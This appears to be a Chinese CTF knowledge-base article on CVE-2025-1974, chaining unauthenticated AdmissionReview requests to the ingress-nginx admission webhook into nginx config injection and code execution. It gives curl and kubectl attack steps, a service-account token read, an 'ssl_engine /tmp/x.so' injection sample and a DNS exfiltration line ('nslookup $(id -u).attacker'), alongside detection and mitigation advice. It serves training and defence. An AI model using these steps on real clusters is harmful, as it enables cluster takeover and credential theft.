---
title: "CTF Web - ingress-nginx 准入控制器：AdmissionReview 配置注入到 RCE"
categories: ["web"]
topics:
  - "ingress-nginx admission webhook 的 TLS 暴露面与调用链"
  - "Ingress annotation 到 nginx.conf 的配置注入路径"
  - "集群内 8443 admission 端口的未授权探测"
  - "从配置注入到任意文件写入与命令执行"
signals:
  - "集群内 8443 端口返回 AdmissionReview 或 webhook 相关错误"
  - "Pod 中存在 /etc/ingress-controller 或 ingress-nginx 二进制"
  - "存在 ValidatingWebhookConfiguration 指向 ingress-nginx-controller-admission"
  - "Ingress annotation 里出现 nginx.ingress.kubernetes.io 前缀且可控"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - ingress-nginx 准入控制器：AdmissionReview 配置注入到 RCE

> **适用版本**：ingress-nginx 1.0–1.11.x（1.11.5 / 1.12.1 之前的带 admission controller 的部署），nginx 1.21+ 与 OpenResty 底座，Kubernetes 1.20+
> **最后更新**：2026-12-10
> **覆盖**：admission 调用链与信任边界、annotation 与 ConfigMap 的配置注入、8443 未授权探测、CVE-2025-1974 机制、文件写入到代码执行、判据与缓解
> **参考**：Kubernetes 动态准入控制设计文档、ingress-nginx 官方部署清单、CVE-2025-1974 公开分析、Kubernetes 网络策略 API、nginx 指令索引

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 判读一：拿到的是「集群内一个容器」而不是「一台 Web 服务器」时，攻击面从 HTTP 转到控制面，先看 ServiceAccount token 与 service DNS。
- 判读二：看到 `8443` 且证书是自签、CN 里带 `ingress-nginx-controller-admission`，说明这是准入控制器，不是业务入口。
- 判读三：给了 Ingress 写权限却给不了 Pod 创建权限，说明预期链路是配置注入而不是起恶意 Pod。
- 判读四：`/etc/ingress-controller/ssl`、`/etc/nginx`、`nginx.conf` 同时出现，说明当前 shell 已在 controller 的挂载命名空间里。
- 判读五：`failurePolicy: Fail` 的 webhook 存在时，打挂它等于打挂 APIServer 的写入通道，这既是 DoS 也是操作节奏的限制。
- 判读六：题目只给一个 `curl` 和一个 IP 时，先扫 `80`、`443`、`8443` 三个端口，8443 通就基本锁定本文路线。

看到 `8443` 返回 `AdmissionReview` 相关错误，说明该端口在跑 admission 服务端，下一步用合法 AdmissionReview 体确认 `allowed` 字段是否可控。

看到 Pod 内存在 `/etc/ingress-controller` 或 `ingress-nginx` 二进制，说明落点就在 controller 容器，下一步查该目录下 `nginx.tmpl`、`nginx.conf` 的可写性与 reload 方式。

看到 `ValidatingWebhookConfiguration` 指向 `ingress-nginx-controller-admission`，说明 APIServer 会把 Ingress/ConfigMap 的变更推给这个 Service，下一步顺着 `clientConfig.service` 找真实端口与后端 Pod IP。

看到 annotation 里出现可控的 `nginx.ingress.kubernetes.io` 前缀，说明已具备配置注入的输入面，下一步确认 controller 是否开了 `allow-snippet-annotations`。

看不到 `kubectl` 但能读 `/var/run/secrets/kubernetes.io/serviceaccount/token`，说明仍可用裸 HTTP 打 APIServer，下一步用 token 列 Ingress 与 webhook 配置。

## 核心知识点

### 1. admission webhook 架构与信任边界

调用链是固定的四段：APIServer 在处理 Ingress/ConfigMap 的 CREATE/UPDATE 时读 `ValidatingWebhookConfiguration` 的 `clientConfig`，按 `caBundle` 校验服务端证书，把请求打到 `Service/ingress-nginx-controller-admission` 的 443，再由 kube-proxy 转到 controller Pod 的 8443 容器端口 `webhook`。

- 第一段是 APIServer 主动出站：它只校验服务端证书，不做客户端身份校验，因此「webhook 收到请求」不等于「请求来自 APIServer」。
- 第二段是 Service 443 到 targetPort 8443 的映射；业务流量另有一个 443，admission 的 Service 必须带 `-admission` 后缀才不会混。
- 第三段是 controller 内的 Go 服务，监听 `:8443` 上的 TLS，常见路由是 `/admission`（validate）与 `/mutate`（mutate），`/healthz` 通常也开着。
- 第四段是证书轮换：Job 生成的 Secret 被挂到 `/usr/local/certificates/`，controller 通过 `--admission-webhook-cert-file` 与 `--admission-webhook-key-file` 读取，证书过期后 APIServer 侧会直接报 TLS 错误。

证书由 `ingress-nginx-admission` Job 生成：先 `create secret tls ingress-nginx-admission`，再用 `kubectl patch` 把 CA 写回 webhook 的 `caBundle`，这一步失败就表现为 `x509: certificate signed by unknown authority`。

两个关键字段决定「能不能打」与「打完有什么副作用」：

| 字段 | 取值 | 对攻击者的含义 |
| --- | --- | --- |
| `failurePolicy` | `Fail` | webhook 不可达时 APIServer 拒绝写入，打挂即 DoS，也意味着探测要控频 |
| `sideEffects` | `None` / `NoneOnDryRun` | 声明无副作用，于是 `dryRun=All` 的请求也会真实送进 webhook，多一条只触发不落库的通道 |
| `timeoutSeconds` | 默认 10 | 超时会被记录为 webhook 调用失败，是盲探测的天然计时器 |
| `admissionReviewVersions` | `v1` / `v1beta1` | 决定请求体格式，写错版本会被 APIServer 直接拒收 |

`rules` 决定拦截范围：默认覆盖 `ingresses` 与 `ingressclasses`，部分版本还带 `configmaps`、`secrets`。只覆盖 Ingress 时，ConfigMap 注入走的是「controller watch 到变更后重渲染」而不是 admission 校验，这条差别决定了你该改哪类对象。

Pod 侧通常同时暴露 80/443（业务）与 8443（admission），但 NodePort/LoadBalancer 一般只映射业务端口，所以 8443 的可达性几乎完全由 Pod 网段与 NetworkPolicy 决定。

### 2. 配置注入链路：从 annotation 到 nginx.conf

渲染顺序分三层，理解层次才知道哪一层能用什么语法：

- 第 1 层是 ConfigMap `ingress-nginx-controller` 的键：`http-snippet`、`server-snippet`、`location-snippet`、`access-log-path`、`error-log-path`，它们分别落进 `http{}`、`server{}`、`location{}` 与全局指令。
- 第 2 层是 Ingress annotation：`configuration-snippet` 进 location，`server-snippet` 进 server，`auth-snippet` 进 auth 子请求块，`rewrite-target` 进 `rewrite` 指令。
- 第 3 层是模板 `nginx.tmpl`：上述内容以字符串原样拼接，模板不做转义，也不检查分号与花括号是否配对。

因此「可控字符串」的实际含义是「可控的 nginx 配置片段」，允许注入的位置清单如下：

- `access-log-path` / `error-log-path`：值被拼进 `access_log <path>;`，路径可控即可写任意文件。
- `http-snippet` / `server-snippet`（ConfigMap）：整段塞进对应块，等于拿到该块内的任意指令。
- `configuration-snippet`（annotation）：塞进 location，能用的指令受 location 上下文限制，但 `return`、`rewrite`、`proxy_pass` 都在。
- `server-snippet`（annotation）：塞进 server，`ssl_engine`、`listen`、`location` 这类 server 级指令可以落地。
- `auth-snippet`：走 auth 子请求路径，历史上过滤比 snippet 系列更松。

截断机制只有两个字符：分号和换行。模板写的是 `access_log {{ $path }};`，当 `$path` 里含 `;` 时，前一条指令提前闭合，后面的内容成为新指令；含换行时同理，`\n` 之后的内容被 nginx 当作独立配置行解析。

```nginx
# 假设模板拼出 access_log /var/log/nginx/access.log;
# 注入值 = "/dev/stdout; ssl_engine /tmp/x.so; #"
access_log /dev/stdout;
ssl_engine /tmp/x.so;
# 注释掉模板自带的结尾分号，避免语法错误
```

块边界也要吃透：`server-snippet` 里再开一个 `location` 是合法的（server 上下文允许），但 `configuration-snippet` 里开 `server` 是非法的，会触发 `"server" directive is not allowed here`，而这个报错恰好是判断注入点上下文的最快指纹。

`allow-snippet-annotations` 默认为 false 之后，annotation 里的 snippet 会被整体丢弃；但 ConfigMap 的 `*-snippet` 键仍被信任，所以同一个集群里「改 annotation 无效、改 ConfigMap 有效」是常见组合。

### 3. CVE-2025-1974 的机制要点

这条链的核心事实是：admission webhook 的 TLS 只提供加密，不提供身份认证，任何能连到 8443 的进程都可以提交一个 `AdmissionReview`，让 controller 用攻击者给的对象渲染一次 nginx 配置。

为什么不需要先认证，可以从四个角度确认：

- 服务端代码只做 `tls.Listen` 与 HTTP 路由，没有 mTLS 的 `ClientAuth` 校验，也没有 token、header 或来源 IP 白名单。
- 网络位置上，8443 暴露在 Pod 网段，任何同集群 Pod（含被打下的业务 Pod）都能直连，攻击者不需要 `create ingress` 权限。
- APIServer 只是「最常见的调用者」，不是「唯一合法调用者」，协议本身不绑定调用方。
- 证书链上，服务端只证明「我是 ingress-nginx-admission」，不要求客户端出示任何身份，握手成功即放行到路由层。

它依赖的前置条件可以收敛成两条：admission 端口从你所在的位置可达；集群里至少有一个可控或可引用的 Ingress（用于让渲染逻辑走到注入分支）。

`AdmissionReview` 的构造要点：`apiVersion` 为 `admission.k8s.io/v1`，`kind` 为 `AdmissionReview`，`request.uid` 任意但响应会回显（用于确认打中的是自己那次请求），`request.object` 放一个 Ingress，其 `metadata.name` 指向已存在的资源名，annotation 里塞注入载荷。

`metadata.name` 必须指向真实资源不是形式要求：渲染逻辑在 name 不存在或类型不匹配时会直接返回 `allowed:true` 而跳过插值，注入内容根本走不到模板，所以先 `kubectl get ingress -A` 抄一个名字。

另一个易被忽略的字段是 `request.operation`：`UPDATE` 分支会读 `oldObject` 做 diff 并可能提前短路，构造时固定成 `CREATE` 能绕开这条分支，让请求直达渲染。

机制上真正致命的一步是「渲染即解析」：controller 为了校验配置合法性，会用内置的 nginx 解析器处理生成的 `nginx.conf`，部分指令在解析期就有副作用，`ssl_engine` 会 `dlopen` 指定路径的 `.so`，`load_module` 会加载模块，`init_by_lua_block` 会在 master 初始化时执行 Lua。

因此利用不一定需要「持久化写入 + reload」两步：只要能把一个可加载对象放到 controller 能读到的路径，再让解析器读到引用它的指令，代码就在 admission 进程里执行了。

影响面之所以是「集群接管」而不是「单个 Pod 失陷」：admission controller 的 ServiceAccount 需要读全部 Secret（校验 Ingress 引用的 TLS Secret），拿到它的身份等于拿到集群里大部分凭据。

同一批公告里还有若干「有 Ingress 写权限即可注入」的同类问题，机制相同、入口不同；本文只围绕未认证的 8443 这条线展开，其余编号不在此展开。

### 4. 探测手法与暴露面判断

探测的目标不是「打进去」，而是先确认「这到底是 admission 还是业务 HTTPS」，两者误判会让后续所有构造白做。

- 第一步看证书：`openssl s_client -connect <pod-ip>:8443 -showcerts` 输出里 CN/SAN 含 `ingress-nginx-controller-admission.<ns>.svc` 就是 admission；含业务域名则是普通入口。
- 第二步看空请求：向 `/admission` POST 一个 `{}`，返回 `400` 且 body 提示无法解析 AdmissionReview，基本可确认服务端类型；返回 HTML 或 404 说明路由不对。
- 第三步看健康检查：`/healthz` 返回 `ok` 是 controller 系组件的共性特征，能进一步排除「仿冒的 8443 服务」。
- 第四步看集群内视角：从 Pod 内用集群内 DNS 名 `ingress-nginx-controller-admission.ingress-nginx.svc` 访问 8443，能通说明 Service 存在且 Endpoints 健康。
- 第五步看响应体结构：`Content-Type` 为 `application/json` 且 body 里出现 `"response"` 与 `"uid"` 两个键，是 admission 的强特征；只有 `Server: nginx` 说明不了任何问题。

固定探测顺序能省掉大量猜测：证书 → `/healthz` → 空 body POST → 合法 AdmissionReview，每一步的失败都对应一个明确原因（版本、路由、网络策略、载荷格式），混着试只会把四类失败压成一个「打不通」。

外部视角还有一个快速旁证：`kubectl get svc` 里 admission Service 若是纯 `ClusterIP` 且没有 NodePort/LoadBalancer，它本来就只对集群内开放，此时唯一入口就是「已经拿到一个 Pod 的 shell」。

`kubectl get validatingwebhookconfigurations` 是最直接的入口枚举：看 `clientConfig.service` 的 name/namespace/port，看 `rules` 覆盖哪些资源，看 `failurePolicy` 与 `sideEffects`，这三项决定了「打哪个 Service」「能触发哪些对象」「打挂了会不会出事」。

NetworkPolicy 是常见的「看得见打不着」原因：允许 80/443 入站、不放行 8443 的策略会让扫描直接超时，此时要么换到同命名空间的 Pod，要么找 `hostNetwork: true` 的节点直连，要么走已被放行的端口做 SSRF 跳板。

8443 与 443 同时暴露时的取舍：443 走的是业务 server 块，能验证注入是否生效（看响应头、看 404 页面），但不接受 AdmissionReview；8443 才能触发渲染路径。实战顺序是先用 443 确认「注入面存在」，再用 8443 确认「渲染路径可达」。

被 NetworkPolicy 挡住时的旁证：`kubectl get endpoints ingress-nginx-controller-admission` 有地址、但 `curl` 超时，说明是策略而非服务问题；此时盲打没有意义，先解决网络位置。

### 5. 从配置注入到代码执行

把「写文件」和「执行」拆成两个独立能力，是这条链最实用的心智模型：注入负责写，解析或 reload 负责执行。

- 写文件原语：让 `access_log <可控路径>` 指向目标文件，再用一次请求把内容写进去。可控部分来自 `log_format` 里的 `$request_uri`、`$http_*`，其中 `$request_uri` 是未解码的原始串，`%0a` 不会变成换行，所以更适合写单行脚本。
- 更稳的写法是用 `$uri`（已解码）配合自定义 `log_format`，把 Lua 片段放进路径里；限制是 URI 不能含空格与换行，需要用 `%20`、`%0a` 并确认解码发生在写日志之前。
- 执行路径一：注入 `ssl_engine /tmp/x.so;`，让解析器在 `nginx -t` 等价阶段 `dlopen`，这是最干净的「配置即执行」。
- 执行路径二：注入 `load_module /tmp/x.so;`，要求版本与 nginx 编译参数匹配，失败会报 `module is not binary compatible`，是明确的可观测信号。
- 执行路径三：写一个 `.lua` 到可写目录，再注入 `init_by_lua_file` 或 `content_by_lua_file` 引用它；前提是镜像带 lua 模块（OpenResty 底座通常满足）。
- 覆盖 `nginx.conf` 后触发 reload：写入渲染目录同名文件，再让 controller 因为 Ingress/ConfigMap 变更重渲染一次；注意重渲染会覆盖你的文件，所以顺序必须是「先注入、后 reload」，或者干脆写进模板不会触碰的路径。

- 权限与路径：controller 容器通常以非 root 运行，可写目录只剩 `/tmp` 与挂载的 `emptyDir`，写 `/etc/nginx` 失败是常见死路，落盘前先 `touch` 验证。
- 写文件的内容约束：`access_log` 默认格式会把时间、状态码、上游耗时一并写入，想让文件成为合法 Lua 或 so，必须自定义 `log_format` 只输出 `$uri` 或 `$http_x_payload`，否则前半行就是垃圾。
- 触发时机差异：`ssl_engine` 与 `load_module` 在配置解析期生效，不需要 reload；`init_by_lua_file` 要等 reload；覆盖 `nginx.conf` 还要等重渲染。三条路线的时间成本依次升高。

落点选择上，ConfigMap 挂载点通常只读，不能直接写；真正可写的是 `emptyDir`、`/tmp`、以及 controller 自己的配置临时目录。若题目把 ConfigMap 用 `subPath` 挂载且允许更新，可以改成「先写 ConfigMap，再等 kubelet 同步」的变体，代价是分钟级延迟，需要看 flag 是否有时间窗。

命令执行确认最小化：先 `id > /tmp/p` 这类无回显写入，再通过业务 443 的静态路径或 `/proc/1/root` 读回；有出网时直接反弹到监听端口。无出网、无回显时，用「写文件成功与否」的布尔差异做盲判，也可以用 DNS 外带（`nslookup $(id -u).attacker`）验证执行，别急着上完整 payload。

### 6. 判据与缓解：区分「设计如此」与「配置错误」

判断一个集群是否处在风险面，看四件事：admission 是否只监听在 clusterIP/Service 而从未映射到节点网段；证书是否轮换且 `caBundle` 与 Secret 同步；annotation 是否启用白名单；审计日志是否能区分 `pods/exec` 与 admission 调用。

- 网络面：`kubectl get svc -n ingress-nginx` 里 admission Service 应为 `ClusterIP`，`type` 是 `NodePort` 或 `LoadBalancer` 就是明确的暴露。
- 权限面：admission controller 的 ClusterRole 若含 `secrets: get/list` 全命名空间，一旦 RCE 即等于集群凭据泄露，这是「为什么这条链评级极高」的直接原因。
- 配置面：`allow-snippet-annotations: "true"` 且允许非管理员创建 Ingress，等于把「配置注入」做成了自助服务。
- 审计面：`pods/exec` 的审计事件里 `verb` 是 `create`、`resource` 是 `pods/exec`、`subresource` 明确；admission 调用在 APIServer 侧不产生独立审计条目，但 webhook 自己的访问日志会记录来源 IP 与路径，两者的差异正是溯源的关键。
- 版本面：读 controller 的镜像 tag 是最快的可行性判断，1.11.5 / 1.12.1 之后 snippet 白名单默认收紧，tag 落在修复线之前才值得试注入。
- 监听面：在 controller 容器里 `ss -lntp` 看到的绑定地址决定可达性，若 8443 只绑 `127.0.0.1`，说明前面有 sidecar 或代理，直连 Pod IP 必然失败。
- 证书面：`kubectl get secret -n ingress-nginx ingress-nginx-admission` 能读到 `tls.crt` 说明 Secret 仍被挂载；轮换失败时这里的内容会与 webhook 的 `caBundle` 不一致，表现为 APIServer 侧 x509 报错。
- 日志面：webhook 访问日志里的来源 IP 若落在 Pod CIDR 而不是 APIServer 所在节点，说明调用来自集群内部而非控制面，这正是未授权利用留下的痕迹。
- 处置面：先断 8443 的可达性，再轮换证书，最后收紧 annotation；顺序反了会让攻击者在「证书还没换、端口还通」的窗口里继续注入。

缓解清单对应到具体开关：把 admission 放在独立 NetworkPolicy 里只允许 APIServer 访问；把 snippet 类 annotation 加准入白名单；把 `failurePolicy` 从 `Fail` 调整为可接受的值前先评估可用性；升级到修复版本并轮换 admission 证书。

对 CTF 而言，「判据」还要反过来用：出题人常故意把 8443 暴露在节点网段并禁用 NetworkPolicy，此时从任意位置直连即可，不必先拿 Pod。

## 攻击链与解题流程

### Step 1：定位自身位置与可用身份

**目的**：判断是「有 token 的 Pod」还是「裸网络探针」，决定后续走 kubectl 还是裸 HTTP。
**命令**：`ls /var/run/secrets/kubernetes.io/serviceaccount/ && cat /etc/hosts && env | grep -i kube`
**失败分支**：无 token 时退化为纯端口探测（Step 3）；`/etc/hosts` 无集群域名说明不在 Pod 网段，直接转节点端口扫描。

### Step 2：枚举 Ingress、ConfigMap 与 webhook 配置

**目的**：找到配置注入的输入面，以及 admission 的真实后端地址。
**命令**：`kubectl get ingress -A -o wide && kubectl get validatingwebhookconfigurations -o yaml && kubectl get svc,endpoints -n ingress-nginx`
**失败分支**：返回 `forbidden` 时用 token 直接打 APIServer 的 `apis/networking.k8s.io/v1/ingresses`；连 List 都不行则退回 Step 3 的纯网络探测。

### Step 3：直连 8443 确认服务端类型

**目的**：确认 8443 是 admission 而不是业务 HTTPS，避免后续构造打错目标。
**命令**：`curl -k -sS --url "$ADM/admission" -H 'Content-Type: application/json' -d '{}' -i`（`ADM` 由协议头加 podIP 与 8443 拼成）
**失败分支**：`connection refused` 是端口未监听或被策略拦截；`404` 换 `/mutate`、`/healthz` 再试；证书 CN 不含 admission 说明打到了业务 Service。

### Step 4：构造 AdmissionReview 触发一次渲染

**目的**：让 controller 用我们提供的 Ingress 对象渲染 nginx.conf，把注入内容带进配置。
**命令**：`curl -k -sS --url "$ADM/admission" -H 'Content-Type: application/json' -d @ar.json`，`ar.json` 里 `apiVersion` 为 `admission.k8s.io/v1`、`request.uid` 自定、`request.object` 为带注入 annotation 的 Ingress。
**失败分支**：`allowed:false` 且 reason 指向 annotation 说明被白名单挡住，改走 ConfigMap 键；`uid` 不匹配说明响应被丢弃，换真实 uuid 重放。

### Step 5：落盘、执行、回收 flag

**目的**：把注入内容变成可执行代码并确认执行结果。
**命令**：先在外部起监听，再依次注入写文件指令与加载指令，最后用业务 443 读回写出的标记文件。
**失败分支**：只写文件未执行说明没触发解析或 reload，检查 `nginx -t` 日志；`ssl_engine` 报错换 `load_module` 或 lua 路线；无出网改用带内写文件回读。

## 常见变体与绕过

- **ConfigMap 注入变体**：annotation 被白名单挡住时改 `http-snippet` / `server-snippet` 键，判据是 annotation 里 `configuration-snippet` 存在但配置未变化。
- **只读挂载绕过**：ConfigMap 挂载只读时改打 `emptyDir` 与 `/tmp`，判据是 `mount | grep -E 'config|tmp'` 的输出可写性。
- **dryRun 触发变体**：利用 `sideEffects: None` 让 `dryRun=All` 的请求也进 webhook，判据是响应里 `allowed` 正常返回但对象未落库。
- **443 与 8443 双入口**：业务 443 用于验证注入生效、8443 用于触发渲染，判据是同一载荷在两端口返回结构不同。
- **证书轮换空窗**：`caBundle` 与 Secret 不同步时 APIServer 侧报 x509 错误，判据是 `kubectl describe` webhook 的失败事件。
- **Lua 路线变体**：写 `.lua` 后靠 `init_by_lua_file` 在 master 初始化阶段执行，判据是镜像内存在 `luajit` 与 `nginx.conf` 中的 `*_by_lua` 指令。
- **SSRF 跳板变体**：从被打下的业务 Pod 以 `curl` 打 podIP:8443，判据是业务侧存在可控 URL 参数且能访问集群网段。
- **时间窗压缩变体**：`failurePolicy: Fail` 下避免反复打挂，改为单次精确注入，判据是 webhook 错误率上升即收手。

## 工具与脚本模板

- `kubectl get validatingwebhookconfigurations -o yaml`：一次拿到 `clientConfig`、`rules`、`failurePolicy`，判断可达性与拦截范围。
- `kubectl get svc,endpoints -n ingress-nginx -o wide`：确认 admission Service 类型是 ClusterIP 还是 NodePort，Endpoints 有没有真实 Pod IP。
- `kubectl get cm ingress-nginx-controller -o yaml`：检查 `allow-snippet-annotations`、`*-snippet`、`*-log-path` 三个关键键。
- `kubectl auth can-i --list -n ingress-nginx`：确认自己是否有 Ingress/ConfigMap 写权限，决定走 annotation 还是纯 8443。
- `openssl s_client -connect <pod-ip>:8443 -showcerts`：读证书 CN/SAN，最快区分 admission 与业务入口。
- `curl -k -sS --url "$ADM/healthz"`：返回 `ok` 即可确认 controller 系组件存活，作为后续构造的前置检查。
- `kubectl get networkpolicy -A -o yaml`：看 8443 是否被 Segment 掉，避免把「策略拦截」误判成「服务不存在」。
- `kubectl logs -n ingress-nginx deploy/ingress-nginx-controller --tail=200`：注入后看 reload 与解析错误，`nginx: [emerg]` 行直接指出注入点上下文是否合法。
- `kubectl get events -A --field-selector reason=FailedCreate`：`failurePolicy: Fail` 时 webhook 失败会在这里堆事件，是盲探测的旁路信号。
- `nmap -p 80,443,8443 --script ssl-cert <node-ip>`：无集群身份时的外部探测，一次拿端口与证书信息。
- `grep -n "snippet\|log-path" /etc/nginx/template/nginx.tmpl`：拿到容器内 shell 后确认模板里哪些插值点没有转义。

```bash
# 生成一个最小可用的 AdmissionReview 请求体（字段名保持大小写）
cat > ar.json <<'EOF'
{"apiVersion":"admission.k8s.io/v1","kind":"AdmissionReview",
 "request":{"uid":"c0ffee-0001","kind":{"group":"networking.k8s.io","version":"v1","kind":"Ingress"},
 "object":{"apiVersion":"networking.k8s.io/v1","kind":"Ingress",
 "metadata":{"name":"<existing-ingress>","namespace":"default",
 "annotations":{"nginx.ingress.kubernetes.io/server-snippet":"<payload>"}}}}}
EOF
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 8443 连接超时而非拒绝 | admission 只监听 Pod 网段，节点侧被 NetworkPolicy 隔离 | 从 Pod 内用 service DNS 打，或找 `hostNetwork` 节点 |
| POST 返回 400 且 body 为空 | 未携带 AdmissionReview 结构或缺少 `Content-Type` | 补齐 `apiVersion`/`kind`/`request.uid` 并显式设置 JSON 头 |
| 注入的指令没有出现在配置里 | `allow-snippet-annotations` 为 false 或版本已过滤 | 改走 ConfigMap 的 `*-snippet` 键 |
| 打挂 webhook 后 APIServer 拒绝写入 | `failurePolicy: Fail` | 控制探测频率，必要时先改 `Ignore`（需权限） |
| 文件写成功但代码没执行 | 渲染目录只被校验一次，未触发 reload 或解析期指令 | 换 `ssl_engine` 这类解析期生效的指令 |
| flag 在 Secret 里但读不到 | RBAC 只给了 Ingress 读权限，没给 `secrets` | 复用 controller 的 SA 身份，或从挂载 token 提权 |

- 验证：`kubectl get validatingwebhookconfigurations -o yaml` 中 `clientConfig.service.port` 为 443 且 name 带 `-admission`，才说明这条链存在。
- 验证：注入前后各拉一次 `nginx.conf`（或看 controller 日志），确认差异里出现自己的字符串，而不是只看 HTTP 200。
- 验证：`curl` 打 `/admission` 的响应里 `response.uid` 与自己发的 `request.uid` 一致，才证明打中的是自己那次请求。
- 验证：`nginx -t` 等价阶段报错文本（如 `directive is not allowed here`）要能对上注入点上下文，据此换插入位置。
- 验证：执行确认用「写文件 + 回读」双证据，不要仅凭 `ssl_engine` 请求返回 200 就判定 RCE 成功。

## 进阶方向

- 为什么 `ssl_engine` 能在配置解析期执行，而 `access_log` 只能写文件：从 nginx 配置解析器与模块加载时机切入。
- admission controller 的 ServiceAccount 权限模型：读全量 Secret 的必要性边界在哪里，能否用 namespace 级 RBAC 收敛。
- `sideEffects` 与 dry-run 语义的组合：哪些 webhook 会因 dry-run 被触发，APIServer 侧的调用记录长什么样。
- 多副本 controller 下的注入一致性：注入只打到某个 Pod 时，reload 与流量分发如何影响利用成功率。
- 审计日志里如何把 admission 调用与普通 API 调用分开：webhook 自身日志、APIServer 事件、容器日志三者的对齐方法。
- 从配置注入到持久化的边界：能否只靠 annotation 在集群里留下跨 Pod 的持久载荷。
- OpenResty 底座与标准 nginx 镜像在 lua 路线上的差异，以及 `load_module` 的 ABI 匹配条件。
- 修复版本的行为差异：snippet 白名单与 admission 前后端校验的落地方式，如何用版本指纹判断是否可打。

## 参考来源

- Kubernetes 动态准入控制（Dynamic Admission Control）官方文档
- Kubernetes 审计日志（Audit Logging）设计提案
- ingress-nginx 官方部署清单与 admission 章节
- ingress-nginx 源码的 `internal/admission/controller` 与 `nginx.tmpl` 模板
- nginx 指令索引：`ssl_engine`、`load_module`、`access_log`、`init_by_lua_block`
- CVE-2025-1974 公开分析（未认证 admission 配置注入导致 RCE）
